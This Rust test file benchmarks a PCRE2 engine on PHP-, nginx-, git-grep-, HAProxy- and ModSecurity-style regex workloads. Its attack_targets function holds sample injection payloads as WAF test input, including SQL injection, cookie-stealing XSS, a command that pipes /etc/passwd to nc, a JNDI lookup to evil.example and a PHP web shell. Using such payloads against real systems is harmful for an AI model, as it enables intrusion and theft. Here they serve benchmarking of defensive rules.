//! PHP's capture workloads (the linear engine's capture path) in-process.
//!
//! PHP's workloads, each the calls PHP 8.4 makes to `pcre2_match` for it:
//! a 64-unit ovector (PHP's preallocated match data), each call from the
//! end of the previous match, and after an empty match one call at the same
//! offset with `PCRE2_NOTEMPTY_ATSTART | PCRE2_ANCHORED` before stepping on.
//!
//! - `logparse`: `preg_match_all` with `/m`, a `^`-anchored access-log
//!   pattern with six groups, over 5000 lines.
//! - `markdown`: six `preg_replace`s in turn on about 5 KB of Markdown,
//!   each on the previous one's output.
//! - `tokenize`: `preg_split` with `PREG_SPLIT_DELIM_CAPTURE` on 10 KB of
//!   code: many matches of one or a few units.
//! - `validate`: anchored e-mail, URL and UUID checks on short strings.
//! - `template`: `preg_replace_callback` of 60 `{{ name }}` placeholders
//!   (bench/consumers/php's).
//!
//! And four where the capture path must not cost more than the plain
//! search: `locations` (nginx's case-insensitive anchored regex
//! locations, mostly missing), `grep-cap` and `grep-word` (`git grep -P`,
//! a UTF-8 line at a time), and `crs` (libmodsecurity's `@rx` with a
//! fresh match data per call over an ordinary request's variables, for the
//! OWASP CRS patterns in the file `CAPTURE_BENCH_CRS` names, one per line;
//! skipped without it). `count_workload` runs one for instruction counts.
//!
//! `workloads_agree_with_the_vm` (always run) checks that every call of
//! every workload gives the same result on the linear engine as on the VM
//! (`CG_PCRE2_EXTRA_NO_LINEAR`). `bench_capture_workloads` (ignored) prints
//! nanoseconds per call for both and a digest of the linear engine's
//! results, which must be the same before and after a change:
//!
//! ```sh
//! cargo test --release -p cg-pcre2 --test capture_workloads -- --ignored --nocapture
//! ```
// Test helpers outside #[test] functions panic on unexpected results too.
#![allow(clippy::panic, clippy::expect_used, clippy::unwrap_used)]

use std::hint::black_box;
use std::time::Instant;

use cg_pcre2::options::*;
use cg_pcre2::{CompileOptions, MatchOptions, MatchState, MatchStatus, Regex};

/// PHP's preallocated match data: 32 pairs.
const OVECTOR: usize = 64;

/// A fixed-seed generator, so the subjects are the same on every run.
struct Lcg(u64);

impl Lcg {
    fn next(&mut self, n: usize) -> usize {
        self.0 = self
            .0
            .wrapping_mul(6_364_136_223_846_793_005)
            .wrapping_add(1_442_695_040_888_963_407);
        ((self.0 >> 33) as usize) % n
    }

    fn pick<'a>(&mut self, items: &[&'a str]) -> &'a str {
        items[self.next(items.len())]
    }
}

fn access_log(lines: usize) -> Vec<u8> {
    let mut g = Lcg(1);
    let methods = ["GET", "GET", "GET", "POST", "PUT", "HEAD"];
    let paths = [
        "/",
        "/index.html",
        "/api/v1/users",
        "/static/app.js",
        "/img/logo.png",
        "/search?q=regex",
        "/login",
        "/api/v1/orders/1234",
    ];
    let agents = [
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "curl/8.5.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) Safari/605.1.15",
    ];
    let mut s = String::new();
    for _ in 0..lines {
        s.push_str(&format!(
            "{}.{}.{}.{} - - [{:02}/Oct/2026:{:02}:{:02}:{:02} +0000] \"{} {} HTTP/1.1\" {} {} \"-\" \"{}\"\n",
            g.next(256),
            g.next(256),
            g.next(256),
            g.next(256),
            1 + g.next(28),
            g.next(24),
            g.next(60),
            g.next(60),
            g.pick(&methods),
            g.pick(&paths),
            g.pick(&["200", "200", "200", "304", "404", "500"]),
            g.next(100_000),
            g.pick(&agents),
        ));
    }
    s.into_bytes()
}

fn words(g: &mut Lcg, n: usize) -> String {
    let w = [
        "the", "regex", "engine", "matches", "a", "pattern", "in", "linear", "time", "with",
        "captures", "and", "returns", "offsets", "for", "each", "group",
    ];
    let mut s = String::new();
    for i in 0..n {
        if i > 0 {
            s.push(' ');
        }
        s.push_str(g.pick(&w));
    }
    s
}

fn markdown(bytes: usize) -> Vec<u8> {
    let mut g = Lcg(2);
    let mut s = String::new();
    let mut section = 0;
    while s.len() < bytes {
        if section % 4 == 0 {
            s.push_str(&format!("# {}\n\n", words(&mut g, 3)));
        }
        s.push_str(&format!("## {}\n\n", words(&mut g, 4)));
        for _ in 0..3 {
            let mut line = String::new();
            for k in 0..6 {
                line.push_str(&words(&mut g, 4));
                line.push(' ');
                match (k + g.next(4)) % 5 {
                    0 => line.push_str(&format!("**{}** ", words(&mut g, 2))),
                    1 => line.push_str(&format!("*{}* ", words(&mut g, 1))),
                    2 => line.push_str(&format!(
                        "[{}](https://example.com/{}) ",
                        words(&mut g, 2),
                        g.next(1000)
                    )),
                    3 => line.push_str(&format!("`{}` ", words(&mut g, 1))),
                    _ => {}
                }
            }
            s.push_str(line.trim_end());
            s.push_str("\n\n");
        }
        section += 1;
    }
    s.into_bytes()
}

fn code(bytes: usize) -> Vec<u8> {
    let mut g = Lcg(3);
    let names = [
        "foo", "bar", "baz", "items", "count", "result", "value", "i",
    ];
    let mut s = String::new();
    while s.len() < bytes {
        let f = g.pick(&names);
        let a = g.pick(&names);
        let b = g.pick(&names);
        s.push_str(&format!(
            "function {f}(${a}, ${b}) {{\n    ${a} = ${b}->{f}[{}] + {};\n    if (${a} >= {}) {{ return ${b}.{a}; }}\n    ${b} = array(${a}, ${b}, {});\n}}\n",
            g.next(10),
            g.next(100),
            g.next(50),
            g.next(9),
        ));
    }
    s.into_bytes()
}

fn validate_inputs() -> Vec<Vec<u8>> {
    let mut g = Lcg(4);
    let mut v = Vec::new();
    for i in 0..600 {
        let s = match i % 6 {
            0 => format!(
                "{}.{}{}@example{}.com",
                words(&mut g, 1),
                words(&mut g, 1),
                g.next(99),
                g.next(9)
            ),
            1 => format!(
                "https://www.example{}.org/path/{}?q={}",
                g.next(9),
                words(&mut g, 1),
                g.next(1000)
            ),
            2 => format!(
                "{:08x}-{:04x}-4{:03x}-a{:03x}-{:012x}",
                g.next(1 << 30),
                g.next(1 << 16),
                g.next(1 << 12),
                g.next(1 << 12),
                g.next(1 << 30)
            ),
            3 => words(&mut g, 3),
            4 => format!("user{}@localhost", g.next(100)),
            _ => format!(
                "http://{}:{}/{}",
                words(&mut g, 1),
                g.next(9000),
                words(&mut g, 1)
            ),
        };
        v.push(s.into_bytes());
    }
    v
}

/// bench/consumers/php's template: 60 `{{ name }}` and `{{ name|filter }}`
/// placeholders among sentences.
fn template() -> Vec<u8> {
    let mut g = Lcg(7);
    let names = ["user", "cart", "total", "date", "title", "item"];
    let mut s = String::new();
    for i in 0..60 {
        s.push_str(&words(&mut g, 8));
        s.push_str(&format!(
            " {{{{ {}{} }}}} ",
            names[i % names.len()],
            if i % 3 == 0 { "|upper" } else { "" }
        ));
    }
    s.into_bytes()
}

/// The variables a WAF rule set scans in one ordinary request: the path
/// and query, header values, and form arguments of 1, 2 and 4 KiB.
fn request_targets() -> Vec<Vec<u8>> {
    let mut g = Lcg(5);
    let mut v: Vec<Vec<u8>> = [
        "/shop/items/1234?q=blue+running+shoes&page=2&sort=price_desc",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "en-US,en;q=0.9,de;q=0.7",
        "session=3f9a2c71e4b84d0f; theme=dark; cart=12%2C44%2C91; consent=analytics%3Dno",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    for kib in [1, 2, 4] {
        let mut s = String::new();
        while s.len() < kib * 1024 {
            s.push_str(&words(&mut g, 6));
            s.push_str(g.pick(&[". ", ", ", "; ", "! ", " - ", "\n"]));
        }
        v.push(s.into_bytes());
    }
    v
}

/// The variables of an attack-shaped request: the URI and the injection
/// payloads of each argument, the ordinary headers, and long arguments
/// with a payload among ordinary text.
fn attack_targets() -> Vec<Vec<u8>> {
    let mut g = Lcg(8);
    let payloads = [
        "1' OR '1'='1",
        "<script>alert(document.cookie)</script>",
        "../../../../etc/passwd",
        ";cat /etc/passwd | nc 10.0.0.1 4444",
        "1 UNION SELECT username, password FROM users--",
        "${jndi:ldap://evil.example/a}",
        "<?php system($_GET['c']); ?>",
    ];
    let mut v: Vec<Vec<u8>> = vec![
        format!(
            "/index.php?id={}&q={}&file={}&cmd={}",
            payloads[0], payloads[1], payloads[2], payloads[3]
        )
        .into_bytes(),
    ];
    v.extend(payloads.iter().map(|p| p.as_bytes().to_vec()));
    v.extend(request_targets().into_iter().skip(1).take(4));
    for kib in [1, 2] {
        let mut s = String::new();
        while s.len() < kib * 1024 {
            s.push_str(&words(&mut g, 6));
            s.push_str(g.pick(&[". ", ", ", "; ", "! ", " - ", "\n"]));
            if g.next(8) == 0 {
                s.push_str(g.pick(&payloads));
                s.push(' ');
            }
        }
        v.push(s.into_bytes());
    }
    v
}

/// nginx regex locations: case-insensitive, anchored, tried in turn for
/// each request path, which most of them miss.
fn locations() -> Vec<(&'static [u8], u32)> {
    let areas = [
        "users", "orders", "items", "carts", "reports", "teams", "files", "tags", "search", "admin",
    ];
    let mut v = Vec::new();
    for a in areas {
        for p in [
            format!("^/{a}/?$"),
            format!("^/{a}/(\\d+)$"),
            format!("^/{a}/(\\d+)/(\\w+)$"),
            format!("^/api/v1/{a}(?:/(\\d+))?$"),
            format!("^/static/{a}/.+\\.(?:css|js|png)$"),
        ] {
            let p: &'static str = Box::leak(p.into_boxed_str());
            v.push((p.as_bytes(), CASELESS));
        }
    }
    v
}

fn request_paths() -> Vec<Vec<u8>> {
    let mut g = Lcg(6);
    (0..200)
        .map(|i| {
            let a = g.pick(&["users", "orders", "blog", "about", "health", "assets"]);
            match i % 5 {
                0 => format!("/{a}/{}", g.next(1000)),
                1 => format!("/assets/{a}/app.{}.js", g.next(99)),
                2 => format!("/{a}/index.html"),
                3 => format!("/api/v2/{a}?page={}", g.next(9)),
                _ => format!("/{a}/{}/edit", g.next(100)),
            }
            .into_bytes()
        })
        .collect()
}

/// The lines of `text`, without their newlines (git grep matches a line at
/// a time).
fn lines(text: &[u8]) -> Vec<Vec<u8>> {
    text.split(|&c| c == b'\n').map(<[u8]>::to_vec).collect()
}

/// The patterns of a rule set, one per line of the file
/// `CAPTURE_BENCH_CRS` names (OWASP CRS's `@rx` operands), compiled as
/// libmodsecurity compiles them; none without the variable. Patterns the
/// library refuses are left out.
/// HAProxy's `path_reg` ACLs (bench-setup/x/haproxy.cfg): five anchored
/// routes per resource, the slugs caseless.
fn haproxy_patterns() -> Vec<(&'static [u8], u32)> {
    let mut v: Vec<(&'static [u8], u32)> = Vec::new();
    for r in [
        "users", "posts", "comments", "tags", "orders", "items", "carts", "invoices", "teams",
        "projects",
    ] {
        for (p, o) in [
            (format!("^/api/v1/{r}$"), 0),
            (format!("^/api/v1/{r}/[0-9]+$"), 0),
            (format!("^/api/v1/{r}/[0-9]+/[a-z]+/[0-9]+$"), 0),
            (format!("^/{r}/[a-z0-9-]+$"), CASELESS),
            (format!("^/admin/{r}(/[0-9]+)?$"), 0),
        ] {
            v.push((Box::leak(p.into_bytes().into_boxed_slice()), o));
        }
    }
    v
}

fn crs_patterns() -> Vec<(&'static [u8], u32)> {
    let Ok(path) = std::env::var("CAPTURE_BENCH_CRS") else {
        return Vec::new();
    };
    let text: &'static [u8] = Box::leak(std::fs::read(path).unwrap().into_boxed_slice());
    text.split(|&c| c == b'\n')
        .filter(|p| !p.is_empty())
        .filter(|p| Regex::new(p, &CompileOptions::with_options(DOTALL | MULTILINE)).is_ok())
        .map(|p| (p, DOTALL | MULTILINE))
        .collect()
}

/// One workload: patterns and how PHP calls them.
enum Calls {
    /// `preg_match_all` (or `preg_split`): every match in the subject.
    All(Vec<u8>),
    /// `preg_replace`: every match, then the replacement (`$n` references)
    /// is the next pattern's subject.
    Replace(Vec<u8>, Vec<&'static [u8]>),
    /// `preg_match` on each input.
    Each(Vec<Vec<u8>>),
    /// libmodsecurity's `@rx`: one call per input and pattern, each with a
    /// fresh match data made from the pattern
    /// (`pcre2_match_data_create_from_pattern`).
    Fresh(Vec<Vec<u8>>),
}

struct Workload {
    name: &'static str,
    patterns: Vec<(&'static [u8], u32)>,
    calls: Calls,
}

fn workloads() -> Vec<Workload> {
    vec![
        Workload {
            name: "logparse",
            patterns: vec![(
                br#"^(\S+) \S+ \S+ \[([^\]]+)\] "(\S+) (\S+) [^"]*" (\d{3}) (\d+)"#,
                MULTILINE,
            )],
            calls: Calls::All(access_log(5000)),
        },
        Workload {
            name: "markdown",
            patterns: vec![
                (br"^## (.*)$", MULTILINE),
                (br"^# (.*)$", MULTILINE),
                (br"\*\*(.+?)\*\*", 0),
                (br"\*(.+?)\*", 0),
                (br"\[([^\]]+)\]\(([^)]+)\)", 0),
                (br"`([^`]+)`", 0),
            ],
            calls: Calls::Replace(
                markdown(5 * 1024),
                vec![
                    b"<h2>$1</h2>",
                    b"<h1>$1</h1>",
                    b"<b>$1</b>",
                    b"<i>$1</i>",
                    b"<a href=\"$2\">$1</a>",
                    b"<code>$1</code>",
                ],
            ),
        },
        Workload {
            name: "tokenize",
            patterns: vec![(br"(\s+|[{}()\[\];,=>.$-])", 0)],
            calls: Calls::All(code(10 * 1024)),
        },
        Workload {
            name: "validate",
            patterns: vec![
                (br"^([a-zA-Z0-9._%+-]+)@([a-zA-Z0-9.-]+\.[a-zA-Z]{2,})$", 0),
                (
                    br"^(https?)://([a-zA-Z0-9.-]+)(?::(\d+))?(/[^\s?#]*)?(?:\?([^\s#]*))?$",
                    0,
                ),
                (
                    br"^[0-9a-f]{8}-[0-9a-f]{4}-[1-5][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$",
                    CASELESS,
                ),
            ],
            calls: Calls::Each(validate_inputs()),
        },
        Workload {
            name: "template",
            patterns: vec![(br"\{\{\s*(\w+)(?:\|(\w+))?\s*\}\}", 0)],
            calls: Calls::Replace(template(), vec![b"<$1>"]),
        },
        Workload {
            name: "locations",
            patterns: locations(),
            calls: Calls::Each(request_paths()),
        },
        Workload {
            name: "grep-cap",
            patterns: vec![(br"function\s+(\w+)\(", UTF)],
            calls: Calls::Each(lines(&code(16 * 1024))),
        },
        Workload {
            name: "grep-word",
            patterns: vec![(br"\bresult\b", UTF | CASELESS)],
            calls: Calls::Each(lines(&markdown(16 * 1024))),
        },
        Workload {
            name: "crs",
            patterns: crs_patterns(),
            calls: Calls::Fresh(request_targets()),
        },
        Workload {
            name: "crs-attack",
            patterns: crs_patterns(),
            calls: Calls::Fresh(attack_targets()),
        },
        // A miss runs every ACL, each with a match data of its own.
        Workload {
            name: "haproxy-miss",
            patterns: haproxy_patterns(),
            calls: Calls::Fresh(vec![
                b"/no/such/path/at/all".to_vec(),
                b"/api/v1/unknown/7".to_vec(),
                b"/admin/nothing".to_vec(),
            ]),
        },
        Workload {
            name: "haproxy-hit",
            patterns: haproxy_patterns(),
            calls: Calls::Fresh(vec![
                b"/api/v1/orders/42/items/7".to_vec(),
                b"/users/a-1".to_vec(),
            ]),
        },
    ]
    .into_iter()
    .filter(|w| !w.patterns.is_empty())
    .collect()
}

/// What a run records: each call's return code and ovector pairs, or
/// nothing when only timing.
struct Run<'r> {
    state: &'r mut MatchState,
    ovector: [usize; OVECTOR],
    calls: usize,
    record: Option<&'r mut Vec<usize>>,
}

impl Run<'_> {
    /// One `pcre2_match` call: `Some(pairs)` on a match.
    fn call(&mut self, re: &Regex, subject: &[u8], start: usize, options: u32) -> Option<usize> {
        self.call_with(re, subject, start, options, OVECTOR)
    }

    /// [`Run::call`] with the first `len` units of the ovector.
    fn call_with(
        &mut self,
        re: &Regex,
        subject: &[u8],
        start: usize,
        options: u32,
        len: usize,
    ) -> Option<usize> {
        self.calls += 1;
        let out = re
            .match_at(
                subject,
                start,
                &MatchOptions::with_options(options),
                self.state,
                &mut self.ovector[..len],
            )
            .unwrap();
        let pairs = match out.status {
            MatchStatus::Matched => out.captures as usize,
            _ => 0,
        };
        if let Some(r) = self.record.as_deref_mut() {
            r.push(start);
            r.push(pairs);
            r.extend_from_slice(&self.ovector[..2 * pairs]);
        }
        (pairs > 0).then_some(pairs)
    }

    /// PHP's global-match loop (`php_pcre_match_impl` and friends): calls
    /// `each(pairs, ovector)` for every match.
    fn all(&mut self, re: &Regex, subject: &[u8], mut each: impl FnMut(usize, &[usize])) {
        let mut start = 0;
        let mut options = 0;
        loop {
            match self.call(re, subject, start, options) {
                Some(pairs) => {
                    each(pairs, &self.ovector);
                    let (s, e) = (self.ovector[0], self.ovector[1]);
                    start = e;
                    options = if s == e {
                        NOTEMPTY_ATSTART | ANCHORED
                    } else {
                        0
                    };
                }
                None if options != 0 => {
                    // After an empty match: step one unit on.
                    if start >= subject.len() {
                        break;
                    }
                    start += 1;
                    options = 0;
                }
                None => break,
            }
        }
    }
}

/// Runs a workload's calls on `res` (one per pattern) with `state`, which
/// PHP keeps for every pattern; returns the number of `pcre2_match` calls.
fn run(
    w: &Workload,
    res: &[Regex],
    state: &mut MatchState,
    record: Option<&mut Vec<usize>>,
) -> usize {
    let mut r = Run {
        state,
        ovector: [UNSET; OVECTOR],
        calls: 0,
        record,
    };
    match &w.calls {
        Calls::All(subject) => {
            for re in res {
                let mut n = 0;
                r.all(re, subject, |pairs, _| n += pairs);
                black_box(n);
            }
        }
        Calls::Replace(subject, replacements) => {
            let mut text = subject.clone();
            for (re, rep) in res.iter().zip(replacements) {
                let mut out = Vec::with_capacity(text.len());
                let mut last = 0;
                r.all(re, &text, |pairs, ov| {
                    out.extend_from_slice(&text[last..ov[0]]);
                    let mut i = 0;
                    while i < rep.len() {
                        if rep[i] == b'$' && i + 1 < rep.len() && rep[i + 1].is_ascii_digit() {
                            let g = (rep[i + 1] - b'0') as usize;
                            if g < pairs && ov[2 * g] != UNSET {
                                out.extend_from_slice(&text[ov[2 * g]..ov[2 * g + 1]]);
                            }
                            i += 2;
                        } else {
                            out.push(rep[i]);
                            i += 1;
                        }
                    }
                    last = ov[1];
                });
                out.extend_from_slice(&text[last..]);
                text = out;
            }
            black_box(text);
        }
        Calls::Each(inputs) => {
            for _ in 0..4 {
                for s in inputs {
                    for re in res {
                        black_box(r.call(re, s, 0, 0));
                    }
                }
            }
        }
        Calls::Fresh(inputs) => {
            for s in inputs {
                for re in res {
                    *r.state = MatchState::new();
                    let len = (2 * (re.capture_count() as usize + 1)).min(OVECTOR);
                    black_box(r.call_with(re, s, 0, 0, len));
                }
            }
        }
    }
    r.calls
}

fn compile(w: &Workload, extra: u32) -> Vec<Regex> {
    w.patterns
        .iter()
        .map(|&(p, o)| {
            let mut opts = CompileOptions::with_options(o);
            opts.extra_options = extra;
            Regex::new(p, &opts).unwrap()
        })
        .collect()
}

/// FNV-1a over the recorded results.
fn digest(v: &[usize]) -> u64 {
    v.iter().fold(0xcbf2_9ce4_8422_2325, |h, &x| {
        (h ^ x as u64).wrapping_mul(0x0000_0100_0000_01b3)
    })
}

#[test]
fn workloads_agree_with_the_vm() {
    for w in workloads() {
        let linear = compile(&w, 0);
        assert!(
            w.name.starts_with("crs") || linear.iter().all(cg_pcre2::linear::is_linear),
            "{}: every pattern runs on the linear engine",
            w.name
        );
        let (mut a, mut b) = (Vec::new(), Vec::new());
        run(&w, &linear, &mut MatchState::new(), Some(&mut a));
        run(
            &w,
            &compile(&w, CG_PCRE2_EXTRA_NO_LINEAR),
            &mut MatchState::new(),
            Some(&mut b),
        );
        assert!(
            a.len() > 100,
            "{}: results recorded: got = {}",
            w.name,
            a.len()
        );
        assert!(
            a == b,
            "{}: linear results: got = differ, wanted = the VM's",
            w.name
        );
    }
}

/// Nanoseconds per call over runs of the workload for at least 5 ms.
fn sample(w: &Workload, res: &[Regex], state: &mut MatchState) -> f64 {
    let t = Instant::now();
    let mut n = 0;
    while n == 0 || t.elapsed().as_micros() < 5000 {
        n += run(w, res, state, None);
    }
    t.elapsed().as_nanos() as f64 / n as f64
}

/// The fastest of `reps` samples of each of `variants`, taken in turn so
/// that the machine's load reaches them alike.
fn time(w: &Workload, variants: &[&[Regex]], reps: usize) -> Vec<f64> {
    let mut best = vec![f64::MAX; variants.len()];
    let mut state = MatchState::new();
    for _ in 0..reps {
        for (b, res) in best.iter_mut().zip(variants) {
            *b = b.min(sample(w, res, &mut state));
        }
    }
    best
}

#[test]
#[ignore = "a benchmark: run with --release --ignored --nocapture"]
fn bench_capture_workloads() {
    let reps = std::env::var("CAPTURE_BENCH_REPS")
        .ok()
        .and_then(|r| r.parse().ok())
        .unwrap_or(40);
    println!("workload        calls  linear ns/call  vm ns/call  digest");
    for w in workloads() {
        // The workload, then each of its patterns alone on its subject.
        let mut parts = vec![(w.name.to_string(), w.patterns.clone())];
        if w.patterns.len() > 1 && w.patterns.len() <= 8 {
            parts.extend(
                w.patterns
                    .iter()
                    .enumerate()
                    .map(|(i, &p)| (format!("{}[{i}]", w.name), vec![p])),
            );
        }
        for (i, (name, patterns)) in parts.into_iter().enumerate() {
            let calls = match (&w.calls, i) {
                (Calls::Replace(s, r), 1..) => Calls::Replace(s.clone(), vec![r[i - 1]]),
                (Calls::Replace(s, r), _) => Calls::Replace(s.clone(), r.clone()),
                (Calls::All(s), _) => Calls::All(s.clone()),
                (Calls::Each(v), _) => Calls::Each(v.clone()),
                (Calls::Fresh(v), _) => Calls::Fresh(v.clone()),
            };
            let part = Workload {
                name: w.name,
                patterns,
                calls,
            };
            let linear = compile(&part, 0);
            let vm = compile(&part, CG_PCRE2_EXTRA_NO_LINEAR);
            let mut rec = Vec::new();
            let calls = run(&part, &linear, &mut MatchState::new(), Some(&mut rec));
            let t = time(&part, &[&linear, &vm], reps);
            println!(
                "{name:<13} {calls:>7}  {:>14.1}  {:>10.1}  {:016x}",
                t[0],
                t[1],
                digest(&rec)
            );
        }
    }
}

/// Runs the workload `CAPTURE_BENCH_ONLY` names `CAPTURE_BENCH_ITERS`
/// times on the linear engine, for counting a process's instructions
/// (`/usr/bin/time -l`, `perf stat`) against a run with 0.
#[test]
#[ignore = "for instruction counts: run with --release --ignored"]
fn count_workload() {
    let only = std::env::var("CAPTURE_BENCH_ONLY").unwrap_or_default();
    let iters: usize = std::env::var("CAPTURE_BENCH_ITERS")
        .ok()
        .and_then(|r| r.parse().ok())
        .unwrap_or(1);
    let mut state = MatchState::new();
    let pick: Option<usize> = std::env::var("CAPTURE_BENCH_PATTERN")
        .ok()
        .and_then(|p| p.parse().ok());
    for mut w in workloads().into_iter().filter(|w| w.name == only) {
        if let Some(i) = pick {
            w.patterns = vec![w.patterns[i]];
        }
        let linear = compile(&w, 0);
        let mut n = 0;
        for _ in 0..iters {
            n += run(&w, &linear, &mut state, None);
        }
        println!("{} calls {n}", w.name);
    }
}

/// `count_workload` on `CAPTURE_BENCH_THREADS` threads at once over the
/// same compiled patterns (HAProxy's shape): nanoseconds per call.
#[test]
#[ignore]
fn bench_threads() {
    let only = std::env::var("CAPTURE_BENCH_ONLY").unwrap_or_default();
    let iters: usize = std::env::var("CAPTURE_BENCH_ITERS")
        .ok()
        .and_then(|r| r.parse().ok())
        .unwrap_or(1);
    let threads: usize = std::env::var("CAPTURE_BENCH_THREADS")
        .ok()
        .and_then(|r| r.parse().ok())
        .unwrap_or(8);
    for w in workloads().into_iter().filter(|w| w.name == only) {
        let linear = compile(&w, 0);
        let t0 = Instant::now();
        let calls: usize = std::thread::scope(|s| {
            let hs: Vec<_> = (0..threads)
                .map(|_| {
                    s.spawn(|| {
                        let mut state = MatchState::new();
                        let mut n = 0;
                        for _ in 0..iters {
                            n += run(&w, &linear, &mut state, None);
                        }
                        n
                    })
                })
                .collect();
            hs.into_iter().map(|h| h.join().unwrap()).sum()
        });
        let ns = t0.elapsed().as_nanos() as f64 * threads as f64 / calls as f64;
        println!("{} threads {threads} calls {calls} ns/call {ns:.1}", w.name);
    }
}
